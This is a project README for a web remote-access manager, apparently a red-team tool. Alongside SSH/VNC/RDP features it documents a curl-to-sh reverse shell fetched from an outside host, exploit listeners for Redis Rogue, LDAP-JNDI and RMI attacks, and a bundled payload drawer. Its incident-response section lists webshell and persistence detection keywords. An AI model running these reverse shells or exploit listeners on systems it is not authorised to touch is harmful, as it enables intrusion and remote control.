**GitHub prerequisites**: install gh (<https://github.com/cli/cli/releases>, `brew install gh` on macOS) → `gh auth login` → make sure the token carries `repo`, `workflow` and `delete_repo` (without `workflow` GitHub answers 404 on workflow writes; fix with `gh auth refresh -s workflow`, and in container deployments sync the refreshed token into the container selected under “Where gh / cloudflared run”: `gh auth token | docker exec -i <container> gh auth login --with-token`) → allow workflows under the repo's Settings → Actions → add `CF_ACCESS_CLIENT_ID` / `CF_ACCESS_CLIENT_SECRET` as repo secrets when Cloudflare Access is enabled.

**GitHub side**: fill in the account / repo (leave blank for a random name) and click “One-click start & connect”. The workflow installs cloudflared, dials back through the tunnel and runs the pty agent; multiple runners produce multiple isolated web terminals.

**Reverse shell from any host (no GitHub needed)**: click “Start listening” in the “One-command reverse shell” block, then run this on any host (the dedicated script hostname `r18.51pwn.com` serves the script on every path):

```bash
# default (rsh.51pwn.com)
curl -fsSL https://r18.51pwn.com | sh

# custom hostname / local temp port: keep the env vars on the right side of the pipe
curl -fsSL https://r18.51pwn.com \
  | RSH_HOST=rsh.51pwn.com RSH_PORT=24433 sh

# when the hostname is behind Cloudflare Access
curl -fsSL https://r18.51pwn.com \
  | CF_ACCESS_CLIENT_ID=<id> CF_ACCESS_CLIENT_SECRET=<secret> sh
```

The script maps the tunnel to a local temp port with `cloudflared access tcp`, runs `sh -li` on a pty (TERM, colors and terminal size match SSH) and cleans up cloudflared on exit. cloudflared is downloaded when missing; when the pty module is unavailable (slim python) it falls back to `socat`. Many hosts and up to 120 concurrent reverse shells are supported, each with its own web terminal.

**Temporary repo cleanup**: tick “delete the temporary repo after all web terminals are closed” and the last terminal closing triggers a GitHub API call that deletes that temporary project — only repos created by this feature and recorded as such are touched, never your other repos. The temporary repo only contains `.github/workflows/*` and the pty agent script, with no tokens, certificates or tunnel credentials.

> The reverse-shell endpoint has no extra authentication — protect the hostname with a Cloudflare Access service token or source restrictions. The public repo only contains the workflow and the pty script; delete it and stop the listener when done.

**Running this app inside Docker (gh / cloudflared live outside)**

The image ships neither `gh` nor `cloudflared`; both usually live on the host or in another container. The panel's “gh / cloudflared execution” selector has two modes:

- `Local`: `gh` / `cloudflared` exist in the current environment (bare metal, or an image you extended yourself).
- `docker exec container`: this app borrows the binaries and credentials of a container through `docker exec`. Requirements:
  1. `/var/run/docker.sock` is mounted (`docker-compose.yml` already does this, and the image includes the docker CLI);
  2. a container on the host has `gh` and `cloudflared` installed and has run `gh auth login` (e.g. `docker run -d --name kali-gh ... sleep infinity`);
  3. fill in that container name in the panel and save. The status grid reports whether the container is reachable and whether gh is logged in.

cloudflared inside that external container must dial back to this app's listener; `127.0.0.1` points at itself, so use the host address:

```yaml
- hostname: rsh.51pwn.com
  service: tcp://host.docker.internal:4433
```

`docker-compose.yml` already declares `extra_hosts: host.docker.internal:host-gateway`, and host port 4433 is published to this container. On Linux external containers that do not resolve `host.docker.internal`, use the host LAN IP instead.

Repo creation, workflow upload, tag creation and deletion all go through `gh api` (no local git checkout), so they work the same whether the command runs locally or in a container.

### Team accounts (admin / normal users / workspace isolation)

Multi-account support is built in: the first page visit asks you to **create the admin account** (there are no built-in credentials), and all pre-existing data (connections, keys, scripts, screenshots) is migrated into that admin workspace automatically.

- **Sign in / out**: every API returns 401 while signed out, so the page only shows the login form. The top bar shows the current account and role; “Sign out” clears the session cookie.
- **Admins add normal accounts**: under “Accounts” in the top bar, set a username (2–32 alphanumerics) and an initial password (min 6 chars), pick “User” or “Admin”, and optionally tick **share my workspace**.
- **Normal accounts are not feature-limited**: SSH / VNC / RDP / Telnet / SFTP / port forwarding / IR scripts / listeners / cloud shell all work; they just cannot see “Accounts”.
- **Workspace isolation**: each account owns `data/workspaces/<account-id>/` containing `connections.db`, `keys/`, `scripts.json` and `screenshots/`. Accounts can neither see nor reference each other's connections and keys. An account with “share my workspace” reads and writes the admin workspace directly (same privileges — use with care).
- **Account management**: disable / enable, reset password (old sessions of that user are invalidated immediately), toggle shared vs. own workspace, delete. You cannot delete yourself or the last admin, and a workspace still shared by others cannot be deleted; deleting an account keeps its data files on disk.
- **Shared services**: Web Netcat listeners and the cloud shell are process-wide singletons (a port can only be bound once) and are visible to every signed-in account.
- **Storage & security**: accounts live in `data/users.json` with PBKDF2-HMAC-SHA256 hashed passwords; session tokens exist only in memory plus an HttpOnly cookie, so a restart requires signing in again. The program does not terminate TLS itself — put it behind a reverse proxy on public networks.

### Incident response scripts

A small, editable script centre that pushes read-only triage commands to any SSH connection and shows the output in the page. Scripts are plain text you can edit online; `sh` / `bash` / `python3` / `perl` are supported, and the argument box is passed as `$1` (e.g. the scan root).

- **WebShell hunt** (`sh`): four-way cross-check over a web root — ① files whose `mtime` is later than their `ctime` (a classic sign of a back-filled timestamp), ② high-risk keyword density (`eval(`, `assert(`, `base64_decode`, `shell_exec`, `Runtime.getRuntime`, `ProcessBuilder` …), ③ files modified in the last 7 days, ④ suspicious one-liners under 2 KB. Prints a summary you can act on.
- **Listening ports and processes** (`sh`): `ss -tulnp` → `netstat` → `lsof` fallback chain, then reverses every pid to its executable path, user and full command line; on macOS/BSD it uses `lsof` and `ps` because `/proc` does not exist.
- **Persistence audit** (`sh`): `authorized_keys` (with permissions and mtime), crontabs, recently added systemd units, `rc.local` / `ld.so.preload` / `profile.d`, and user-level autostart entries with suspicious `curl|wget|base64|nc` patterns.
- **Editing**: the left list holds built-ins (marked `builtin`) and your own scripts. Save creates a new script or updates the selected one; built-ins can be "restore default"d but not deleted; "delete" only applies to custom ones. Timeout is per script (default 120 s, max 1800 s) and output is capped at 4 MB.
- **Storage**: `data/workspaces/<account-id>/scripts.json` (per account). Built-in scripts carry a revision number so a code upgrade refreshes them automatically, while your own scripts are never touched.

### Command snippets (⚡ in the SSH session toolbar)

A per-browser library of named snippets: give a name and a block of text, click the name, and that text is **pasted into the current SSH terminal** — exactly as if you had pasted it yourself, so you stay in control of when it runs.

- **Click the name** = paste without pressing Enter; **Shift+Click** = paste and run (a trailing newline is added only if the snippet has none).
- **New / Edit / Delete**: each snippet has a name, an optional group and multi-line content. `⌘/Ctrl+Enter` saves from the editor; `Tab` inserts two spaces.
- **Bulk import**: every block starts with `## name [group]` and everything until the next `##` is its content — paste a whole script collection at once. Re-importing the same name+group updates it instead of duplicating.
- **Export** writes the same `##` format to the clipboard, so a library can be moved between machines or into version control.
- **Find fast**: search box matches name, group and content; the group dropdown filters. Handy when a library grows to hundreds of entries.
- **Variables**: `${host}`, `${user}`, `${name}`, `${port}` are replaced with the current connection's values at paste time.
- **Storage**: `localStorage` (`rcm.snippets.v1`), shared by all connections in this browser — nothing is sent to the server.

### Network map (🕸 in the SSH session toolbar)

Click `🕸` in an SSH session and the app samples that host's live connections (`hostname`, `ip`, `ss`/`netstat`; read-only, nothing installed on the remote) and draws them as an SVG topology: **nodes are IP addresses, lines are established connections labelled `service:port`**, so you can see at a glance what the box is talking to and over which service.

![Network map panel](img/netgraph-panel.jpg)

- **Local addresses are green** and carry their listening-port count (`192.0.2.10 | ⊙11`); peer hosts are coloured by service family, and a dashed stub marks a local address with no established connection.
- **Every service family has its own icon** — ssh, http/https, mysql, oracle, redis, kafka, smb/nfs, dns, mail — with a legend strip under the header showing how many links of each family are in play.
- **Merged links show a count**: several connections to the same peer and port render as one line with `×N` in the same pill instead of N overlapping lines.

![Network map with many services](img/netgraph-services.jpg)

- **Labels follow the line**: the `service:port` text sits on its curve and rotates with the tangent, so it reads along the link instead of floating beside it; when several links join the same pair of hosts, each label is nudged a few pixels onto its own curve so pills never stack, and when a line would cut through an unrelated node its curvature is increased to route around it.
- **Interactive**: drag nodes to re-arrange (auto layout on open), drag the background to pan, wheel to zoom, double-click a node to focus, `⟲` to re-fit, `↻` to re-collect.
- **Same rules as everything else**: only the SSH session you already have is used, the collection is read-only, and the result stays in the browser.

### Hack-Tools drawer

The left edge carries a drawer with [Hack-Tools](https://github.com/LasCC/Hack-Tools) (bundled from `hktdist`, served at `/hktdist/`), handy for copying payloads and one-liners while working in a session.

`web/hktdist` is not a hand-copied snapshot: it is the webpack build output of the upstream project, regenerated by `scripts/hktdist.sh` (resolve version → `codeload` tarball → `npm install --legacy-peer-deps` with pinned React/TypeScript versions → `npm run build` → copy `dist/`). The script records the upstream tag, commit SHA and build time in `web/hktdist/.hktdist.json`. `./up.sh` leaves it alone by default (the Dockerfile just uses the copy in the repo and no longer pulls a Node image); run `./up.sh --hkt` to refresh it, and the release workflow regenerates it from the latest upstream release before compiling the binaries — a shipped build never carries a stale copy.

- Click the `🛠` tab (or swipe right from the left edge on touch screens) to open it, `✕` or `Esc` to hide; click the tab again to toggle.
- The iframe loads lazily — nothing is fetched until the first open — and the open/closed state is remembered in `localStorage`.
- `↗` opens it in its own tab if you need more room.
- **Resize**: drag the thin handle on the panel's right edge (the cursor turns into `↔`) to widen or narrow it — 260 px up to 96% of the viewport; double-click the handle to go back to the 420 px default. The width is remembered in `localStorage`.

### Toolbox (floating layer: CyberChef / JWT / Payload Playground / Decoder++)

A `🧰 Toolbox` button on the toolbar (or `Ctrl`/`⌘`+`Shift`+`K`) opens a launcher, and every tool opens in a **floating window** that can be dragged, resized from all eight edges, minimized, maximized, or docked to the left/right edge exactly like the Hack-Tools drawer.

| Tool | What it is | How it is integrated |
| --- | --- | --- |
| 🧪 CyberChef | [gchq/CyberChef](https://github.com/gchq/CyberChef) — the data-manipulation workbench | the official release zip is unpacked into `web/tools/cyberchef/` (served at `/tools/cyberchef/`) |
| 🔑 JWT | First-party decoder/verifier | hand-written single page (`tools-src/jwt/`): decodes header/payload, verifies HS*/RS*/PS*/ES* with WebCrypto or a JWKS URL, signs tokens, builds `alg=none` and expired variants |
| 🎯 Payload Playground | [payload-playground](https://www.npmjs.com/package/payload-playground) (MIT) generators | the npm package is bundled for the browser with esbuild into `/tools/payload/lib.js`; the UI in `tools-src/payload/` drives 24 generators plus ~16 utilities |
| 🧬 Decoder++ pipeline | A Decoder++-style decode pipeline | hand-written page (`tools-src/decoder/`): chained encode/decode/hash/gzip/JWT/hexdump steps, plus automatic multi-layer decoding |

Nothing here is a copy-pasted snapshot: versions are pinned in `toolsets.version`, and `scripts/toolsets.sh` rebuilds everything from upstream on demand.

```bash
./scripts/toolsets.sh            # fill in whatever is missing (skips tools already at the pinned version)
./scripts/toolsets.sh --force    # rebuild all (CyberChef is ~80 MB to download)
./scripts/toolsets.sh --only jwt # rebuild a single tool
./up.sh --tools                  # image build + forced toolbox refresh
```

- The artifacts land in `web/tools/` and are **gitignored** (CyberChef alone unpacks to ~80 MB, far too large for the repo). `./up.sh` starts the script automatically when they are missing, and the Dockerfile fails the build with a hint instead of shipping a broken toolbox.
- `main.go` serves `/tools` from disk (`registerToolsRoutes`) rather than `//go:embed`, so the binary stays small; entry HTML is `no-cache`, hashed assets are cached for a week. `.wasm`/`.woff2`/`.map` MIME types are registered explicitly.
- Release builds ship these artifacts as a separate asset `remote-connect-manager-toolbox_<version>.tar.gz` (the release job runs `scripts/toolsets.sh`); extract it next to the program (`<dir>/web/tools/...`) to enable the toolbox. Docker images already include them. `.github/workflows/release.yml` builds it once per release and fails the run if the script breaks.
- The floating layer lives at z-index 9000+, above the session view (3000–4600) and the upload overlay, and it is re-parented into `document.fullscreenElement` so it also works while a session is full-screen.
- Window geometry, dock side and width are stored in `localStorage` (`rcm.tw.geo`, `rcm.tw.dockWidth`); the iframe is only loaded on first open; dragging temporarily sets `pointer-events: none` on the iframe so the pointer never gets swallowed.
- Keys: drag the title bar to move, drag any edge/corner to resize, `⇤` dock left (cycle left → right → floating), `⛶` maximize, `—` minimize to a chip in the bottom-left, `✕` close, `Esc` minimizes the window that has focus.

> The Payload Playground website itself is closed-source and sends `frame-ancestors 'self'`, so it cannot be embedded; the generators come from its MIT npm package instead. Decoder++ is a Qt desktop app (GPL), so this project ships a compatible web pipeline rather than embedding Qt in the container.

### Auto-update (CLI / server)

The browser-served build upgrades itself too, with three situations handled differently:

- **Standalone binary** (`./remote-connect-manager -data ...`, no container): same flow as the desktop build — pill `⬆ vX.Y.Z` → download the `remote-connect-manager_<version>_<goos>_<goarch>` package → verify → *Restart & install*. The script waits for the old PID to exit, copies the new binary over the old path (keeping a `.rcm-new` temp file), then relaunches it **with the same command-line arguments and runtime env** (`PORT`, `RCM_DATA_DIR`, `GUACD_ADDR`, `RCM_DRIVE_PATH`, `SSH_SCAN_DIR`, `TUNNEL_PORT_BASE/MAX`, `NETCAT_PUBLIC_HOST`, `RCM_UPDATE_REPO`), so the service comes back on the same address and data directory.
- **Supervised (systemd / launchd / docker health supervisor)**: set `RCM_NO_RELAUNCH=1` (systemd sets `INVOCATION_ID` automatically, which counts too) and the script only replaces the file — your service manager restarts it. Or set `RCM_RESTART_CMD` to your own restart command (e.g. `systemctl --user restart rcm`) and the script runs exactly that.
- **Container**: the image cannot replace itself, so the dialog explains it and offers a one-click *Copy upgrade command* (`docker compose pull && docker compose up -d`) instead of a download button. `GET /api/version` reports `mode: "container"`, `installable: false`.

Nothing in the data directory is touched: only the executable (or the `.app` on macOS) is replaced, and a failed replacement rolls back.

### Internationalization

The UI ships with Chinese and English. The `EN` / `中` button in the toolbar switches instantly and the choice is stored in `localStorage`; static labels use `data-i18n` keys, dynamically rendered text is matched against a phrase dictionary, and anything not yet translated falls back to Chinese rather than showing a key.

The **About** dialog follows the same setting: it loads `README.md` when the UI is English and `README.zh-CN.md` when it is Chinese, and switching language while the dialog is open re-renders it in place.

> Listener ports are **services exposed to the network**: start and stop them only in the environment you need, and stop them when you are done. Do not expose shell / LDAP / Redis listeners to the public internet without protection. Any incoming session can be taken over by anyone who opens this page, so add access control yourself (reverse-proxy auth, VPN, security groups).

### VNC / RDP / Telnet

- VNC is forwarded raw over WebSocket to the noVNC client; when the server requires a password the one saved in the config is used automatically.
- **VNC quality control**: the "quality" setting in the connection offers high / balanced / smooth, mapping to noVNC's `qualityLevel` and `compressionLevel` (9/3, 6/6, 3/9). The picture is not scaled — only color precision and compression strength change; pick "smooth" when it stutters.
- RDP / Telnet complete the Guacamole handshake in the backend (`select → args → size/image/video/audio/timezone → connect → ready`); the frontend only renders and sends input, and `guacd` is provided by a separate service in compose.
- **Adjustable RDP quality**: the "quality" setting maps to RDP color depth — 24-bit (high), 16-bit (recommended, saves bandwidth), 8-bit (fastest). Resolution is unchanged and only color precision drops, so bandwidth and stutter decrease; reconnect for the change to take effect.
- **Lossy encoding preferred**: during the handshake it declares `image/webp → image/jpeg → image/png` in that order, keeping large frames away from lossless PNG, and sets `force-lossless=false`.
- **RDP file transfer**: with the shared drive enabled (`drive-name=rcm`), an "⇪" upload button appears in the session toolbar and the chosen files show up in the remote shared drive — `\\tsclient\rcm` on Windows, `~/thinclient_drives/rcm` on xrdp.
- **Shared drive download**: click "🖴" in the RDP session toolbar to open the "shared drive" panel — browse directories, download files (resumable), drag files to the desktop or a local folder, or use "sync to local" to write the whole current directory into a local folder. The shared drive is rooted at guacd's `drive-path` (`/tmp/rcm-drive` by default) and, in the Docker deployment, shares the host's `./data/rdp-drive`; after the remote side writes files there, click "refresh" to see and download them. If guacd issues Guacamole `file` / `filesystem` push instructions, the browser also pops the download automatically (`onfile` and `onfilesystem` are both wired up).
- **Two-way clipboard**: `Cmd+V` / `Ctrl+V` locally pushes text to the remote through the Guacamole clipboard stream; text copied on the remote side is written back to the local system clipboard (falling back to `execCommand` outside HTTPS).
- **Audio**: the handshake declares `audio/L16`, `audio/L8`, and RDP session audio plays directly in the browser (after you click the session view once, to satisfy the browser autoplay policy).
- **Telnet**: a new connection type with port 23 by default, reusing the same guacd channel; colors, font size and the `xterm-256color` terminal type are already tuned. Telnet is plaintext — use it only on an internal network or inside a tunnel.

### Session window

- Zoom (`−` / `⟲` / `+`), fullscreen (`⛶`).
- **Minimize (`↘`)**: animates the window proportionally back to its card position without **interrupting** the connection, and the card is tagged "running"; clicking the card again scales it back from the card position and restores the same session.
- **Close (`✕`)**: takes a screenshot, waits for the upload to finish, then disconnects, and finally refreshes that card's background.

| Shortcut | Effect |
| --- | --- |
| `Cmd+V` / `Ctrl+V` | paste text; if the clipboard holds files and the session is SSH, upload them to the remote current directory |
| `Cmd+C` (macOS) / `Ctrl+Shift+C` (Windows, Linux) | write the terminal selection to the system clipboard |
| `Ctrl+C` | sends SIGINT as usual, never intercepted by the copy logic |

### Card backgrounds

- While a session is running the view is checked for changes every 2 seconds (downsampled fingerprint comparison); when it changed, an upload happens at most every **10 seconds** and replaces the card background. Updates continue after minimizing to the background.
- Screenshots are downsampled to JPEG and the server keeps only the latest one per connection, so running everything for a long time will not fill the disk.

### Keyboard navigation and quick IP filter

- **Focusable cards**: every connection / listener thumbnail card can receive focus with `Tab`; `←` `↑` `→` `↓` move focus spatially between cards, and `Enter` (or Space) opens the matching connection / listener. Small action buttons inside cards are skipped by `Tab`, so it cycles directly between cards.
- **Type digits to filter by IP**: when no connection session, dialog or text input is focused, just type digits anywhere on the page to filter cards by the digit sequence of their IP (dots are ignored — typing `1921680200` matches `192.168.0.200`). A status pill at the top shows the current query, the match count and the available keys.
- When the filter leaves exactly one card, that card is focused automatically and `Enter` opens it immediately. `Backspace` removes the last digit, `Esc` clears the filter; opening a connection clears the filter and shows all cards again.
- The top-bar "Sign out" button is an icon-only button placed at the far right, with a tooltip that follows the UI language.

### Hover light effects

- **Cards**: moving the pointer over a card shows a radial spotlight following the cursor plus a gradient border highlight; on hover the card lifts and scales, the screenshot zooms and brightens, placeholder icons glow in the card's accent color, and running cards keep and intensify their status glow.
- **Buttons**: every button shows an animated neon border flow, a diagonal sheen sweep and a breathing outer glow on hover; primary / secondary buttons shift their gradient, lift and glow their label, and destructive actions switch to a red glow automatically.
- **Links**: footer links expand a glowing blue → cyan → purple gradient underline that keeps flowing, while the label lifts and glows. README / Markdown links, SFTP download links and Hack-Tools header links get an animated gradient underline / highlight background and neon text glow.
- Honors `prefers-reduced-motion`, disabling transforms and sheen animations when enabled.

### Auto-update (desktop)

Desktop builds check this repo's latest Release on startup and never get stuck on an old version:

- **Check**: `GET /api/update` queries `releases/latest` once and caches the answer for 6 hours under `<data dir>/updates/latest.json`, so anonymous GitHub rate limits are not an issue; failed lookups fall back to the stale cache instead of nagging. Dev builds (`version == "dev"`) skip the check entirely.
- **Prompt**: when a newer tag exists, a pulsing `⬆ vX.Y.Z` pill appears in the top bar left of ⚙. Clicking it opens a dialog with current/latest version, asset name and size, release notes and a link to the release page.
- **Download**: the desktop build downloads the matching `remote-connect-manager-desktop_<version>_<goos>_<goarch>.*` asset automatically (toggle it off in Settings → *Download updates automatically*), verifies `Content-Length`, and checks sha256 against `SHA256SUMS` when the release ships one.
- **Install**: the archive is unpacked inside Go (zip / tar.gz, with path-traversal guards) and the build must really contain this platform's binary. The app then writes `updates/install.sh` (or `install.bat` on Windows) and exits; the script waits for the PID to disappear, moves the old `.app` / binary aside, puts the new one in place and reopens the app. macOS replaces the whole `.app` with `ditto` and clears the quarantine flag. Unwritable directories are reported before anything is touched.
- **Server mode**: no self-replacement. The dialog only shows versions, release notes and a *Copy upgrade command* button (`docker compose pull && docker compose up -d`).
- **Settings**: *Check for updates on startup* and *Download updates automatically (desktop)* live in the ⚙ dialog and are stored locally.
- **Env**: `RCM_UPDATE_REPO` overrides the GitHub repo used for checks.

## Highlights

- **Zero client**: open a browser and go — no terminal / remote desktop software on every device.
- **Works out of the box**: keys from `~/.ssh` are taken over at startup, so your existing passwordless setup needs no changes.
- **Offline buildable**: frontend and Go dependencies are both vendored, so `docker build` needs no internet.
- **Data is just files**: JSON plus screenshot files — backup means copying `data/`, no database dependency.
- **Sessions stay alive**: minimizing only "tucks it into the card"; SSH / remote desktop sessions keep running in the background and can be reopened any time.
- **Two-way file transfer**: SSH supports drag-and-drop / paste upload, panel download, drag out to the desktop and whole-directory sync; RDP moves files both ways through the shared drive.
- **Clipboard everywhere**: text syncs both ways, terminal selections copy straight to the system clipboard, and pasting needs no context menu.
- **Single binary with embedded frontend**: `go build` produces one executable with the frontend packaged inside.
- **Team ready**: multi-account with admin-created users, PBKDF2 password hashing and per-account workspaces (connections / keys / scripts / screenshots), or an opt-in shared workspace.
- **Keyboard friendly**: cards support `Tab` / arrow-key navigation and `Enter` to open; with nothing open, just type digits to filter configs by IP.
- **Built-in toolbox**: CyberChef, a JWT decoder/verifier, Payload Playground and a Decoder++-style pipeline open as draggable, resizable, dockable floating windows over any screen — including a full-screen session.

## Tech stack

| Layer | Technology |
| --- | --- |
| Backend | Go 1.21+, Gin, gorilla/websocket |
| SSH | `golang.org/x/crypto/ssh` (key/password auth, PTY, WindowChange, port forwarding) |
| SFTP | `github.com/pkg/sftp` (independent on-demand sessions, same authentication) |
| VNC | WebSocket ↔ TCP raw forwarding + noVNC 1.4 |
| RDP | Guacamole protocol tunnel + `guacd` 1.5.5 |
| Telnet | Guacamole protocol tunnel + `guacd` 1.5.5 (terminal rendering) |
| Frontend | vanilla JS, xterm.js 5.3 (with the canvas renderer used for screenshots), noVNC, guacamole-common-js |
| Storage | Accounts and workspaces: `data/users.json` + `data/workspaces/<account-id>/` (JSON files + screenshots) |
| Deployment | Docker multi-stage build + docker compose |

## Building

### Local build

Go 1.21+ is required. Dependencies ship with the repository (`vendor/`), so no network is needed:

```bash
git clone https://github.com/hktalent/remote-connect-manager.git
cd remote-connect-manager

# offline build with vendor
GOFLAGS=-mod=vendor go build -o remote-connect-manager .

# optional: run it
PORT=8080 ./remote-connect-manager
```

> To update dependencies, run `GOFLAGS=-mod=mod GOPROXY=https://goproxy.cn,direct go mod tidy` and then `go mod vendor`.

### Cross-platform release (GitHub Actions)

The repository includes [.github/workflows/release.yml](.github/workflows/release.yml): **pushing a `v*` tag builds and publishes a release automatically**, producing standalone executables that do not need Docker.

```bash
git tag v1.0.0
git push origin v1.0.0
```

The workflow builds five targets in parallel and uploads them to the release:

| Platform | Architecture | Artifact |
| --- | --- | --- |
| Linux | amd64 / arm64 | `remote-connect-manager_<version>_linux_<arch>.tar.gz` |
| macOS | amd64 (Intel) / arm64 (Apple Silicon) | `remote-connect-manager_<version>_darwin_<arch>.tar.gz` |
| Windows | amd64 | `remote-connect-manager_<version>_windows_amd64.zip` |

- Build flags: `CGO_ENABLED=0` (fully static, no C dependencies), `-trimpath`, `-ldflags "-s -w -X main.version=<tag>"`; the `web/` frontend is embedded into the binary via `embed.FS`.
- You can also trigger it manually from the Actions page (`Release → Run workflow`) with a version number.
- To reproduce a platform build locally:

```bash
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 GOFLAGS=-mod=vendor \
  go build -trimpath -ldflags "-s -w -X main.version=v1.0.0" -o rcm.exe .
```

### Docker build

After changing code, one command rebuilds and restarts (no arguments needed, and `web/hktdist` is left untouched):

```bash
./up.sh                 # build image → compose down → compose up -d
./up.sh --hkt           # also sync Hack-Tools to the latest upstream and rebuild it locally
./up.sh --no-cache      # build image layers without cache
```

Or build directly:

```bash
docker build -t remote-connect-manager:latest .
```

Multi-stage build: a static binary is compiled offline in the `golang` image and copied into `debian:bookworm-slim`; the image keeps only the executable, `web/`, `payloads/` and the start script; the Hack-Tools frontend is taken from `web/hktdist` in the repo, so the build needs no network.

#### Tagging and pushing the image

```bash
docker tag remote-connect-manager:latest hktalent/remote-connect-manager:latest
docker tag remote-connect-manager:latest hktalent/remote-connect-manager:20261118

docker push hktalent/remote-connect-manager:latest
docker push hktalent/remote-connect-manager:20261118
```

When the host cannot reach Docker Hub (`registry-1.docker.io` times out / gets reset), `docker push` fails — the push is performed by dockerd, which does not read proxy variables from the command line. To bypass the daemon, export the image and push it through a SOCKS proxy with `crane`:

```bash
docker save remote-connect-manager:latest | gzip -1 > /tmp/rcm-image.tar.gz
gunzip -c /tmp/rcm-image.tar.gz > /tmp/rcm-image.tar      # crane needs an uncompressed OCI tar

HTTPS_PROXY=socks5://127.0.0.1:1081 ALL_PROXY=socks5://127.0.0.1:1081 \
  crane push /tmp/rcm-image.tar hktalent/remote-connect-manager:latest
HTTPS_PROXY=socks5://127.0.0.1:1081 \
  crane tag hktalent/remote-connect-manager:latest 20261118
```

- Check credentials first: `crane auth login docker.io -u hktalent` (or reuse the `~/.docker/config.json` already logged in by Docker Desktop); `docker-credential-desktop list` tells you whether a docker.io entry really exists.
- To verify only the link (not credentials), `curl --socks5-hostname 127.0.0.1:1081 -o /dev/null -w '%{http_code}' https://registry-1.docker.io/v2/` returning `401` means the egress path works.

Already published on Docker Hub (`linux/amd64`, digest `sha256:6a7c9611…`), ready to pull and run:

```bash
docker pull hktalent/remote-connect-manager:latest          # or :20261118

docker run -d --name remote-connect-manager \
  -p 8088:8080 \
  -p 8888:8888 -p 6379:6379 -p 1389:1389 -p 8090:8090 -p 1099:1099 \
  -e NETCAT_PUBLIC_HOST=192.168.0.135 \
  -v "$PWD/data:/app/data" \
  hktalent/remote-connect-manager:latest
```

> A single container gives you SSH / VNC / Web Netcat only; RDP / Telnet additionally need a `guacd` (`docker run -d -p 4822:4822 guacamole/guacd:1.5.5` plus `GUACD_ADDR`). Using compose is simpler.

## Usage

### 1. Start with docker compose (recommended)

```bash
cd remote-connect-manager
docker compose up -d --build
```

Then open: <http://localhost:8088>

compose brings up two containers:

- `remote-connect-manager`: the main service, host `8088` → container `8080`.
- `rcm-guacd`: `guacamole/guacd:1.5.5`, serving RDP / Telnet.

Default mounts and settings (see [docker-compose.yml](docker-compose.yml)):

| Item | Description |
| --- | --- |
| `./data:/app/data` | config, keys and screenshots persisted on the host |
| `${HOME}/.ssh:/host-ssh:ro` | host SSH directory mounted read-only, keys imported automatically at startup |
| `./data/rdp-drive:/tmp/rcm-drive` | shared by both containers, the RDP shared drive root (files downloaded in the browser live here) |
| `PORT=8080` | listen port inside the container |
| `GUACD_ADDR=guacd:4822` | guacd address used by RDP / Telnet |
| `NETCAT_PUBLIC_HOST` | externally visible host for the LDAP `javaCodeBase` in the Web Netcat seed listeners, taken from `.env` (`127.0.0.1` by default; set it to an IP the target can reach when attacking) |
| `8888 / 6379 / 1389 / 8090 / 1099` | built-in exp listeners: reverse shell / Redis Rogue / LDAP-JNDI / JNDI CodeBase / RMI; change both sides together |
| `9000-9010` | generic Web Netcat listener range; listeners you create must use a port inside it (or add a matching mapping) to be reachable from the host |
| `4433` | local listener port for the cloud shell; keep it in sync with `data/rsh.json` |
| `host.docker.internal:host-gateway` | lets the container reach virtual machines / forwarded ports on the host |

To change the port just edit the left side of `"8088:8080"` in compose, e.g. `"9090:8080"`.

### 2. Standalone (Windows / macOS / Linux, no Docker)

Download the package for your platform from [Releases](https://github.com/hktalent/remote-connect-manager/releases), unpack it and run it **in the same directory** (config, keys and screenshots are written to `data/` in the current directory by default):

**macOS / Linux**

```bash
tar -xzf remote-connect-manager_<version>_<platform>_<arch>.tar.gz
chmod +x remote-connect-manager
./remote-connect-manager              # default :8080
PORT=9090 ./remote-connect-manager    # different port
```

> If macOS reports "cannot verify the developer" on first run, right-click → Open, or run `xattr -d com.apple.quarantine ./remote-connect-manager`.

**Windows**

```powershell
# after unpacking the zip, open PowerShell in that directory
.\remote-connect-manager.exe
# different port
$env:PORT=9090; .\remote-connect-manager.exe
```

Open <http://127.0.0.1:8080> and start using it.

Notes for standalone mode:

- **The data directory follows the working directory**: `data/users.json` and `data/workspaces/` (connections, keys, screenshots, scripts) are all relative to the current directory at startup. Start it from a fixed directory (Windows shortcuts need "Start in" set), and copy `data/` when migrating.
- **Key source**: `$HOME/.ssh` is scanned automatically (Windows: `C:\Users\<you>\.ssh`); use `SSH_SCAN_DIR` to scan a different directory.
- **RDP depends on guacd**: SSH / VNC work out of the box, RDP needs a `guacd` on the machine or the LAN:

```bash
docker run -d --name guacd -p 4822:4822 guacamole/guacd:1.5.5   # only this one container
GUACD_ADDR=127.0.0.1:4822 ./remote-connect-manager
```

- In **production** turn off Gin's debug output: `GIN_MODE=release ./remote-connect-manager`.
- The version string comes from build-time injection and is printed on the first log line (e.g. `remote-connect-manager v1.0.0`).

### 3. Configure a connection

1. Click "+ new connection" at the top-right, pick a type (SSH / VNC / RDP / Telnet) and fill in host, port and username.
2. For SSH choose "key" authentication and pick a key; if the private key has a passphrase, put it in the password field. For VNC / RDP / Telnet just enter the password.
3. Save, then click the card to connect. Work in the terminal as usual; window resizes are synced to the remote side.
4. Click `↘` to go back to the card view (the session keeps running), or `✕` to end the session (the card background is refreshed to the last screen automatically).

### 4. Keys

Click "key management" at the top-right:

- "scan ~/.ssh" rescans and imports new keys;
- "generate new key" creates a key pair with the given name;
- each key can "copy public key" (paste into `~/.ssh/authorized_keys` on the target), "edit" (rename / change content) or "delete".

Key files actually live in `data/workspaces/<account-id>/keys/`; the source directory can be set with the `SSH_SCAN_DIR` environment variable (by default `/host-ssh` then `$HOME/.ssh`).

## Environment variables

| Variable | Default | Description |
| --- | --- | --- |
| `PORT` | `8080` | HTTP listen port |
| `GUACD_ADDR` | `127.0.0.1:4822` | guacd address, used by RDP |
| `SSH_SCAN_DIR` | `/host-ssh` → `$HOME/.ssh` | key scan directory |
| `NETCAT_PUBLIC_HOST` | `127.0.0.1` | externally visible address used by Web Netcat to build the LDAP `javaCodeBase` (a local IP the target can reach) |
| `NETCAT_PAYLOAD_SEED` | `payloads/` next to the executable | seed directory for built-in payloads, copied to `data/netcat-payloads/` on first start (existing files are not overwritten) |

## Configuration reference

### Data directory

All runtime data lives under `data/` in the startup directory (inside the container it is `/app/data`). Multi-account data is isolated per workspace:

```
data/
├── users.json                  # account store (PBKDF2 hashes, no plaintext passwords)
├── workspaces/                 # one workspace per account
│   └── <account-id>/
│       ├── connections.db      # connection config, a JSON array (not SQLite)
│       ├── keys/               # key store: private keys / public keys / .manifest.json
│       ├── scripts.json        # incident-response scripts (built-ins + your own)
